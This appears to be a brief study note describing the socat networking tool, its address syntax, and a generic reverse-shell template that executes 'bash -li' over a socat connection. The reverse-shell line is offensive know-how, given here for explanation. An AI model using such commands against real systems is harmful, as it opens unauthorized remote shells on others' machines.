Basically netcat with steroids.

It provides a link between two points.
Between a listener and a keyboard, a listener and a file, a listener and another listener, etc.

The syntax is different than nc.

Syntax:
`socat socat-address socat-address `
or for reverse shells:
`socat socat-address EXEC:"bash -li"`

If we want to connect to our own machine we can use `-` instead of the socat-address.

Socat address syntax:
`protocol:<ip-address>:<port>`

